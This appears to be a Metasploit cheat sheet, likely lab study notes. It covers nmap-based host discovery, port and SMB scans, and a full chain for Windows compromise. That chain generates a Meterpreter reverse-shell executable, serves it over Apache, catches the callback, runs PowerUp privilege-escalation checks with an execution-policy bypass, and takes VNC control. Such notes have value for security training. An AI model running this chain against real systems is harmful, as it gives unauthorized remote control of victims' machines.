Metasploit: https://www.metasploit.com/

# Common Steps for Initialize Metasploit
```bash
service postgresql start
msfconsole
db_status
exit

# Init DB
msfdb init
service postgresql restart
msfconsole
db_status

# Save scan result to "Test" and import to DB
nmap -Pn -sS -A -oX Test 10.10.1.0/24
db_import Test
```

# General commands

| Command | Note |
|--|--|
| `hosts` | List imported hosts from `nmap` report. |
| `services` | List imported services on detected hosts from `nmap` report. |
| `search portscan` | Search modules. |
| `back` | Revert to msf commandline. |
| `hosts -R` | Automatically set RHOSTS with the discovered hosts present in our database (imported from `nmap` report). |

# Run Modules

SYN scan:
```bash
use auxiliary/scanner/portscan/syn
set INTERFACE eth0
set PORTS 80
set RHOSTS 10.10.1.5-23
set THREADS 50
run
```

TCP scan for open ports:
```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.10.1.22
run
```

Check "Windows version" and "Samba versions on Linux"
```bash
use auxiliary/scanner/smb/smb_version
set RHOSTS 10.10.1.5-23
set THREADS 11
run
```

# Get Access by VNC

On Linux:
```bash
# Generate payload
msfvenom -p windows/meterpreter/reverse_tcp --platform windows -a x86 -f exe LHOST=10.10.1.13 LPORT=444 -o /home/attacker/Desktop/Test.exe

# Start up Apache httpd
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share
chown -R www-data:www-data /var/www/html/share
cp /home/attacker/Desktop/Test.exe /var/www/html/share
service apache2 start

# Enter Metasploit console:
msfconsole

use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.1.13
set LPORT 444
exploit
```

On Windows:
- Visit `http://10.10.1.13/share` and download/run `Test.exe` on Windows.

On Linux:
```bash
# If the Meterpreter shell is not automatically connected to the session:
sessions -i 1

# After we have a tunnel to Windows, check if we have access:
sysinfo

upload /root/PowerSploit/Privesc/PowerUp.ps1 PowerUp.ps1
shell

# "PowerUp.ps1" is under "c:\Users\Admin\Downloads"
powershell -ExecutionPolicy Bypass -Command ". .\PowerUp.ps1;Invoke-AllChecks"

# Revert to the Meterpreter session.
exit

# Exploit VNC vulnerability and access VNC
run vnc
```